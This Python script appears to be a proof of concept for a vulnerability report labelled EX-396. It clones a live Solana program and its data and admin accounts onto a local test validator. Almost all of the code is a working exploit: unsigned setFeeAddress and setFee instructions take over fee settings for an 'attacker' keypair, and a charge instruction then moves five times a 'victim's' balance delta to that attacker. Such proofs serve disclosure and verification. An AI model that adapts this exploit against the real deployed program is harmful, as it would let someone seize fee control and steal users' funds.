#!/usr/bin/env python3
"""Fresh local-validator proof for EX-396 using live-cloned program/data/admin accounts.
Generates ephemeral in-memory keypairs, writes only public fixture JSONs to /tmp,
never writes private keys to disk. Run from repo root; prints result JSON to stdout.
"""
import base64, hashlib, json, os, shutil, struct, subprocess, sys, time, urllib.request
from solders.keypair import Keypair
from solders.pubkey import Pubkey
from solders.instruction import Instruction, AccountMeta
from solders.transaction import Transaction
from solana.rpc.api import Client
from solders.hash import Hash

HERE = os.path.dirname(os.path.abspath(__file__))
PROG = Pubkey.from_string("c7RDNLE2ptRygabJHdP8nsyKFBoYEGksrcqrtccCdsx")
DATA = Pubkey.from_string("2cdywn9izhfv5osqdWmggQadMSFN1AeExoeb1UBmURFD")
ADMIN = Pubkey.from_string("EA6dbkbb9VdNYWkEUPga7Vg2hGtoS7VPHQyNisn15yyL")
SYSTEM = Pubkey.from_string("11111111111111111111111111111111")
WORK = "/tmp/ex396_dsx_run"
RPC = "http://127.0.0.1:19099"
LEDGER = WORK + "/ledger"
VALIDATOR = "~/.local/share/solana/install/active_release/bin/solana-test-validator"

fresh = json.load(open(os.path.join(HERE, "fresh_rpc_reads.json")))
accts = fresh["endpoints"]["https://solana-rpc.publicnode.com"]["getAccountInfo"]

def rawrpc(method, params):
    req = urllib.request.Request(RPC, data=json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)

def sim(ixs, payer):
    bh = Hash.from_string(rawrpc("getLatestBlockhash", [{"commitment": "processed"}])["result"]["value"]["blockhash"])
    tx = Transaction.new_signed_with_payer(ixs, payer.pubkey(), [payer], bh)
    body = {"jsonrpc": "2.0", "id": 1, "method": "simulateTransaction",
            "params": [base64.b64encode(bytes(tx)).decode(),
                       {"encoding": "base64", "sigVerify": False, "replaceRecentBlockhash": True, "commitment": "processed"}]}
    req = urllib.request.Request(RPC, data=json.dumps(body).encode(), headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        v = (json.load(r).get("result") or {}).get("value") or {}
    return {"err": v.get("err"), "logs": (v.get("logs") or [])[-6:]}

def send(ixs, signers, payer):
    bh = Hash.from_string(rawrpc("getLatestBlockhash", [{"commitment": "processed"}])["result"]["value"]["blockhash"])
    tx = Transaction.new_signed_with_payer(ixs, payer.pubkey(), signers, bh)
    r = rawrpc("sendTransaction", [base64.b64encode(bytes(tx)).decode(),
                                   {"encoding": "base64", "skipPreflight": True}])
    sig = r.get("result")
    if not sig: return {"err": r}
    for _ in range(160):
        st = rawrpc("getSignatureStatuses", [[sig], {"searchTransactionHistory": True}])
        v = (st.get("result", {}).get("value") or [None])[0]
        if v is not None and (v.get("err") or v.get("confirmationStatus") in ("confirmed", "finalized")):
            return {"sig": sig, "slot": v.get("slot"), "err": v.get("err"), "status": v.get("confirmationStatus")}
        time.sleep(0.25)
    return {"sig": sig, "err": "timeout"}

def data_state():
    v = rawrpc("getAccountInfo", [str(DATA), {"encoding": "base64", "commitment": "confirmed"}])["result"]["value"]
    raw = base64.b64decode(v["data"][0])
    return {"lamports": v["lamports"], "fee": struct.unpack("<Q", raw[16:24])[0],
            "fee_address_hex": raw[24:56].hex(), "last_snapshot": struct.unpack("<Q", raw[56:64])[0],
            "last_snapshot_address_hex": raw[64:96].hex()}

def bal(pk): return rawrpc("getBalance", [str(pk), {"commitment": "confirmed"}])["result"]["value"]

if os.path.exists(WORK): shutil.rmtree(WORK)
os.makedirs(WORK, exist_ok=True)
# extract ELF from fresh programdata account
pd_account = fresh["endpoints"]["https://solana-rpc.publicnode.com"]["getAccountInfo"]["programdata"]["result"]["value"]
pd_raw = base64.b64decode(pd_account["data"][0])
elf = pd_raw[45:]
elf_path = WORK + "/program.so"
open(elf_path, "wb").write(elf)
elf_sha256 = hashlib.sha256(elf).hexdigest()

def fixture(pubkey, value):
    return {"pubkey": str(pubkey), "account": {"lamports": value["lamports"], "data": value["data"],
            "owner": value["owner"], "executable": value["executable"], "rentEpoch": value.get("rentEpoch", 0)}}

data_val = accts["data_pda"]["result"]["value"]
admin_val = accts["admin"]["result"]["value"]
json.dump(fixture(DATA, data_val), open(WORK + "/data.json", "w"))
json.dump(fixture(ADMIN, admin_val), open(WORK + "/admin.json", "w"))

# fresh ephemeral keypairs; only public accounts written to fixture json (no secret bytes on disk)
payer = Keypair(); victim = Keypair(); attacker = Keypair()
def sys_fixture(kp, lamports):
    return {"pubkey": str(kp.pubkey()), "account": {"lamports": lamports, "data": ["", "base64"],
            "owner": str(SYSTEM), "executable": False, "rentEpoch": 0}}
json.dump(sys_fixture(payer, 20_000_000_000), open(WORK + "/payer.json", "w"))
json.dump(sys_fixture(victim, 10_000_000_000), open(WORK + "/victim.json", "w"))
json.dump(sys_fixture(attacker, 1_000_000_000), open(WORK + "/attacker.json", "w"))

cmd = [VALIDATOR, "--ledger", LEDGER, "--rpc-port", "19099", "--faucet-port", "19100",
       "--gossip-port", "19000", "--dynamic-port-range", "19001-19100",
       "--bpf-program", str(PROG), elf_path,
       "--account", str(DATA), WORK + "/data.json",
       "--account", str(ADMIN), WORK + "/admin.json",
       "--account", str(payer.pubkey()), WORK + "/payer.json",
       "--account", str(victim.pubkey()), WORK + "/victim.json",
       "--account", str(attacker.pubkey()), WORK + "/attacker.json",
       "--reset", "--quiet"]
logf = open(WORK + "/validator.log", "w")
proc = subprocess.Popen(cmd, stdout=logf, stderr=subprocess.STDOUT)
res = {"program": str(PROG), "data_pda": str(DATA), "admin": str(ADMIN),
       "fresh_source_slot": fresh["parsed_primary"]["slot"],
       "live_elf_sha256": fresh["parsed_primary"]["programdata"]["elf_sha256"],
       "validator_elf_sha256": elf_sha256,
       "ephemeral_pubkeys": {"payer": str(payer.pubkey()), "victim": str(victim.pubkey()), "attacker": str(attacker.pubkey())}}
try:
    ready = False
    for _ in range(120):
        try:
            if rawrpc("getHealth", []).get("result") == "ok":
                ready = True; break
        except Exception:
            pass
        time.sleep(0.5)
    if not ready: raise RuntimeError("validator not ready")
    time.sleep(0.5)
    SEL_SETFEE = bytes.fromhex("129a1812edd61350")
    SEL_SETFEEADDR = bytes.fromhex("474eadf740f316ac")
    SEL_SNAPSHOT = bytes.fromhex("90ec0685e9a0155e")
    SEL_CHARGE = bytes.fromhex("1a37c5d15d4df20f")
    res["initial_state"] = data_state()

    ix_setaddr = Instruction(PROG, SEL_SETFEEADDR + bytes(attacker.pubkey()),
                             [AccountMeta(DATA, False, True), AccountMeta(ADMIN, False, False)])
    ix_setfee = Instruction(PROG, SEL_SETFEE + (50000).to_bytes(8, "little"),
                            [AccountMeta(DATA, False, True), AccountMeta(ADMIN, False, False)])
    bad = Pubkey.from_bytes(os.urandom(32))
    ix_bad = Instruction(PROG, SEL_SETFEEADDR + bytes(attacker.pubkey()),
                         [AccountMeta(DATA, False, True), AccountMeta(bad, False, False)])
    res["sim_unsigned_setFeeAddress"] = sim([ix_setaddr], payer)
    res["sim_unsigned_setFee_50000"] = sim([ix_setfee], payer)
    res["sim_wrong_admin_key"] = sim([ix_bad], payer)

    res["confirmed_setFeeAddress_unsigned"] = send([ix_setaddr], [payer], payer)
    res["state_after_setFeeAddress"] = data_state()
    res["confirmed_setFee_unsigned"] = send([ix_setfee], [payer], payer)
    res["state_after_setFee"] = data_state()

    # charge negative control: snapshot victim, transfer +1 SOL from payer to victim, then try charge with victim NOT signing
    ix_snap = Instruction(PROG, SEL_SNAPSHOT, [AccountMeta(DATA, False, True), AccountMeta(victim.pubkey(), False, True)])
    res["confirmed_snapshot_victim_unsigned"] = send([ix_snap], [payer], payer)
    res["victim_after_snapshot"] = bal(victim.pubkey())
    ix_xfer = Instruction(SYSTEM, (2).to_bytes(4, "little") + (1_000_000_000).to_bytes(8, "little"),
                          [AccountMeta(payer.pubkey(), True, True), AccountMeta(victim.pubkey(), False, True)])
    res["confirmed_transfer_1SOL_to_victim"] = send([ix_xfer], [payer], payer)
    res["victim_after_transfer"] = bal(victim.pubkey())
    ix_charge_nosig = Instruction(PROG, SEL_CHARGE, [
        AccountMeta(DATA, False, True), AccountMeta(victim.pubkey(), False, True),
        AccountMeta(attacker.pubkey(), False, True), AccountMeta(SYSTEM, False, False)])
    res["sim_charge_victim_nonsigner"] = sim([ix_charge_nosig], payer)
    res["confirmed_charge_victim_nonsigner_attempt"] = send([ix_charge_nosig], [payer], payer)
    res["state_after_failed_nonsigner_charge"] = data_state()
    res["victim_after_failed_charge"] = bal(victim.pubkey())
    res["attacker_fee_after_failed_charge"] = bal(attacker.pubkey())

    # positive control: victim signs charge -> 500% of 1 SOL delta = 5 SOL transferred to attacker
    ix_charge = Instruction(PROG, SEL_CHARGE, [
        AccountMeta(DATA, False, True), AccountMeta(victim.pubkey(), True, True),
        AccountMeta(attacker.pubkey(), False, True), AccountMeta(SYSTEM, False, False)])
    pre_v, pre_a = bal(victim.pubkey()), bal(attacker.pubkey())
    res["confirmed_charge_victim_signer"] = send([ix_charge], [victim, payer], payer)
    post_v, post_a = bal(victim.pubkey()), bal(attacker.pubkey())
    res["victim_charge_positive_control"] = {"victim_before": pre_v, "victim_after": post_v,
        "attacker_fee_before": pre_a, "attacker_fee_after": post_a,
        "attacker_fee_delta": post_a - pre_a, "victim_delta": post_v - pre_v,
        "state": data_state()}
finally:
    proc.terminate()
    try: proc.wait(timeout=10)
    except Exception: proc.kill()
    logf.close()
print(json.dumps(res, indent=1))
